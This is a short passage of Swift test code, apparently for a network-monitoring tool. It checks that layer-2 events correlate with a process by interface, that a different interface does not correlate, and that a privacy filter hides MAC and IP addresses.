        #expect(l2Sign.evidence.contains { $0.contains("Correlated (same interface en0") && $0.contains("craft (PID 77)") })

        let utunSign = try #require(signs.first { $0.title.contains("IP-in-IP") })
        #expect(!utunSign.evidence.joined().contains("craft"), "Different interface must not correlate")

        // Privacy veil hides MAC addresses in L2 events and IPs in unmatched packets.
        var veil = Veil()
        let covered = tracker.covered(by: &veil)
        #expect(!covered.l2Activity.contains { $0.item.destination.contains("aa:bb") })
        #expect(!covered.unmatchedPackets.contains { $0.item.remoteIP == "9.9.9.9" })
    }
}
